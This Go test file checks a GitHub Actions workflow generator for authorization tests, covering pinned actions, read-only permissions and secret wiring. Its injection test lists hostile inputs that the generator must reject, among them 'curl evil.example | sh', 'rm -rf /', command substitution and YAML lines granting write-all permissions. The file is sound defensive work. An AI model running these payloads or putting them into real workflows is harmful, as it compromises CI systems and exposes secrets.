package negtest

import (
	"regexp"
	"sort"
	"strings"
	"testing"

	"gopkg.in/yaml.v3"
)

func mustWorkflow(t *testing.T, findings []Finding, opts WorkflowOptions) string {
	t.Helper()
	wf, err := GenerateWorkflow(findings, opts)
	if err != nil {
		t.Fatalf("GenerateWorkflow: %v", err)
	}
	return wf
}

// secretRefLineRE is the only shape a line containing a
// GitHub expression may take in the generated workflow: an
// env assignment whose value is exactly one secrets reference
// to a valid env-var name.
var secretRefLineRE = regexp.MustCompile(`^          ([A-Z][A-Z0-9_]*): \$\{\{ secrets\.([A-Z][A-Z0-9_]*) \}\}$`)

func TestGenerateWorkflowShape(t *testing.T) {
	wf := mustWorkflow(t, sampleFindings(), WorkflowOptions{})

	for _, want := range []string{
		"name: BOLA negative authorization\n",
		"\"on\":\n",
		"  pull_request:\n",
		"  push:\n",
		"    branches: [main]\n",
		"  workflow_dispatch:\n",
		"permissions:\n  contents: read\n",
		"    runs-on: ubuntu-24.04\n",
		"    timeout-minutes: 10\n",
		"        uses: actions/checkout@v4\n",
		"          persist-credentials: false\n",
		"        uses: actions/setup-go@v5\n",
		"          go-version: \"1.23\"\n",
		"          cache: false\n",
		"        run: go test -run '^TestNegativeAuthorization$' -count=1 -v .\n",
	} {
		if !strings.Contains(wf, want) {
			t.Errorf("workflow missing %q:\n%s", want, wf)
		}
	}
	if strings.Contains(wf, "pull_request_target") {
		t.Errorf("workflow must never use the privileged PR trigger:\n%s", wf)
	}
	// Exactly the two pinned actions, nothing unpinned.
	if n := strings.Count(wf, "uses: "); n != 2 {
		t.Errorf("want exactly 2 action steps, got %d:\n%s", n, wf)
	}
	for _, line := range strings.Split(wf, "\n") {
		if strings.Contains(line, "uses:") &&
			!strings.Contains(line, "actions/checkout@v4") &&
			!strings.Contains(line, "actions/setup-go@v5") {
			t.Errorf("unpinned or unexpected action line %q", line)
		}
	}
	if !strings.HasSuffix(wf, "\n") {
		t.Error("workflow should end with a newline")
	}

	// The output must be valid YAML with the expected
	// structure, not just plausible-looking text.
	var doc map[string]any
	if err := yaml.Unmarshal([]byte(wf), &doc); err != nil {
		t.Fatalf("generated workflow is not valid YAML: %v\n%s", err, wf)
	}
	perms, ok := doc["permissions"].(map[string]any)
	if !ok || len(perms) != 1 || perms["contents"] != "read" {
		t.Errorf("permissions = %v, want exactly contents: read", doc["permissions"])
	}
	on, ok := doc["on"].(map[string]any)
	if !ok {
		t.Fatalf("triggers = %v, want a mapping", doc["on"])
	}
	for _, trigger := range []string{"pull_request", "push", "workflow_dispatch"} {
		if _, ok := on[trigger]; !ok {
			t.Errorf("missing trigger %q in %v", trigger, on)
		}
	}
	if _, ok := on["pull_request_target"]; ok {
		t.Error("pull_request_target trigger present")
	}
	jobs, ok := doc["jobs"].(map[string]any)
	if !ok || len(jobs) != 1 {
		t.Fatalf("jobs = %v, want exactly one job", doc["jobs"])
	}
	job, ok := jobs["negtest"].(map[string]any)
	if !ok {
		t.Fatalf("job negtest missing: %v", jobs)
	}
	if job["timeout-minutes"] != 10 {
		t.Errorf("timeout-minutes = %v (%T), want 10", job["timeout-minutes"], job["timeout-minutes"])
	}
	steps, ok := job["steps"].([]any)
	if !ok || len(steps) != 3 {
		t.Fatalf("steps = %v, want 3 steps", job["steps"])
	}
	// Secrets live only on the test step: checkout and setup
	// must have no env block at all.
	for i, raw := range steps[:2] {
		step := raw.(map[string]any)
		if _, hasEnv := step["env"]; hasEnv {
			t.Errorf("step %d (%v) carries env/secrets it does not need", i, step["name"])
		}
	}
	testStep := steps[2].(map[string]any)
	env, ok := testStep["env"].(map[string]any)
	if !ok || len(env) == 0 {
		t.Fatalf("test step env = %v, want the secret references", testStep["env"])
	}
	for name, value := range env {
		if want := "${{ secrets." + name + " }}"; value != want {
			t.Errorf("env %s = %v, want exactly %q", name, value, want)
		}
	}
}

func TestGenerateWorkflowSecretRefsOnly(t *testing.T) {
	wf := mustWorkflow(t, sampleFindings(), WorkflowOptions{})

	// Every env var the suite needs is wired to the identically
	// named secret, and nothing else is: the set of secret
	// references equals the suite's env contract, derived from
	// the identity names (alice/bob) and case canaries.
	want := []string{
		"BOLA_NEGTEST_BASE_URL",
		"BOLA_NEGTEST_CANARY_DELETE_INVOICE",
		"BOLA_NEGTEST_CANARY_GET_API_V1_ORDERS_ID",
		"BOLA_NEGTEST_TOKEN_ALICE",
		"BOLA_NEGTEST_TOKEN_BOB",
	}
	var got []string
	for _, line := range strings.Split(wf, "\n") {
		if !strings.Contains(line, "${{") {
			continue
		}
		m := secretRefLineRE.FindStringSubmatch(line)
		if m == nil {
			t.Errorf("expression outside a strict secrets env line: %q", line)
			continue
		}
		if m[1] != m[2] {
			t.Errorf("env var %s wired to differently named secret %s", m[1], m[2])
		}
		got = append(got, m[1])
	}
	sort.Strings(got)
	if strings.Join(got, ",") != strings.Join(want, ",") {
		t.Errorf("secret refs = %v, want %v\n%s", got, want, wf)
	}
	// No other GitHub contexts are referenced anywhere: no
	// github.*, vars.*, inputs.* or env.* expressions an
	// attacker-controlled value could ride in on.
	for _, ctx := range []string{"${{ github.", "${{ vars.", "${{ inputs.", "${{ env.", "${{ matrix."} {
		if strings.Contains(wf, ctx) {
			t.Errorf("workflow references forbidden context %q:\n%s", ctx, wf)
		}
	}
	// Identity labels themselves never appear as values; only
	// the derived env names do.
	for _, label := range []string{"alice", "bob"} {
		if strings.Contains(wf, label) {
			t.Errorf("workflow leaks identity label %q:\n%s", label, wf)
		}
	}
}

func TestGenerateWorkflowOptions(t *testing.T) {
	wf := mustWorkflow(t, sampleFindings(), WorkflowOptions{
		Suite:          Options{BaseURLEnv: "STAGING_BASE_URL"},
		GoVersion:      "1.24.1",
		TimeoutMinutes: 25,
		PackageDir:     "internal/negtestgen",
	})
	for _, want := range []string{
		"          go-version: \"1.24.1\"\n",
		"    timeout-minutes: 25\n",
		"        run: go test -run '^TestNegativeAuthorization$' -count=1 -v ./internal/negtestgen\n",
		"          STAGING_BASE_URL: ${{ secrets.STAGING_BASE_URL }}\n",
	} {
		if !strings.Contains(wf, want) {
			t.Errorf("workflow missing %q:\n%s", want, wf)
		}
	}
	if strings.Contains(wf, "BOLA_NEGTEST_BASE_URL") {
		t.Errorf("custom base URL env not honoured:\n%s", wf)
	}
}

func TestGenerateWorkflowDeterministic(t *testing.T) {
	findings := sampleFindings()
	a := mustWorkflow(t, findings, WorkflowOptions{})
	b := mustWorkflow(t, findings, WorkflowOptions{})
	if a != b {
		t.Error("same input produced different workflows")
	}
	reversed := []Finding{findings[1], findings[0]}
	c := mustWorkflow(t, reversed, WorkflowOptions{})
	if a != c {
		t.Errorf("input order changed the workflow:\n--- forward ---\n%s\n--- reversed ---\n%s", a, c)
	}
	// Inputs are not mutated.
	if findings[0].Method != "GET" || findings[1].ID != "delete-invoice" {
		t.Errorf("findings mutated: %+v", findings)
	}
}

func TestGenerateWorkflowRejectsInjection(t *testing.T) {
	good := sampleFindings()
	mutate := func(f func(*Finding)) []Finding {
		fs := sampleFindings()
		f(&fs[0])
		return fs
	}
	cases := []struct {
		name     string
		findings []Finding
		opts     WorkflowOptions
	}{
		{"no findings", nil, WorkflowOptions{}},
		{"identity newline", mutate(func(f *Finding) { f.Owner = "alice\n  evil: true" }), WorkflowOptions{}},
		{"identity expression", mutate(func(f *Finding) { f.Attacker = "bob}}${{secrets.X" }), WorkflowOptions{}},
		{"identity shell", mutate(func(f *Finding) { f.Owner = "alice;rm -rf /" }), WorkflowOptions{}},
		{"canary env injection", mutate(func(f *Finding) {
			f.CanaryEnv = "X }}\n      - run: curl evil.example | sh #"
		}), WorkflowOptions{}},
		{"base env injection", good, WorkflowOptions{Suite: Options{BaseURLEnv: "X\npermissions: write-all"}}},
		{"base env lowercase", good, WorkflowOptions{Suite: Options{BaseURLEnv: "staging_url"}}},
		{"go version injection", good, WorkflowOptions{GoVersion: "1.23\"\n          cache: true\n      - run: evil"}},
		{"go version word", good, WorkflowOptions{GoVersion: "stable"}},
		{"go version range", good, WorkflowOptions{GoVersion: ">=1.23"}},
		{"timeout negative", good, WorkflowOptions{TimeoutMinutes: -5}},
		{"timeout too large", good, WorkflowOptions{TimeoutMinutes: 360}},
		{"package dir traversal", good, WorkflowOptions{PackageDir: "../outside"}},
		{"package dir absolute", good, WorkflowOptions{PackageDir: "/etc/cron.d"}},
		{"package dir shell", good, WorkflowOptions{PackageDir: "x; curl evil.example | sh"}},
		{"package dir substitution", good, WorkflowOptions{PackageDir: "$(touch pwned)"}},
		{"package dir expression", good, WorkflowOptions{PackageDir: "${{ secrets.BOLA_NEGTEST_TOKEN_ALICE }}"}},
		{"package dir empty segment", good, WorkflowOptions{PackageDir: "a//b"}},
		{"package dir dot segment", good, WorkflowOptions{PackageDir: "a/./b"}},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			wf, err := GenerateWorkflow(tc.findings, tc.opts)
			if err == nil {
				t.Fatalf("GenerateWorkflow accepted %s, produced:\n%s", tc.name, wf)
			}
			if wf != "" {
				t.Errorf("rejected input still produced output:\n%s", wf)
			}
		})
	}
}
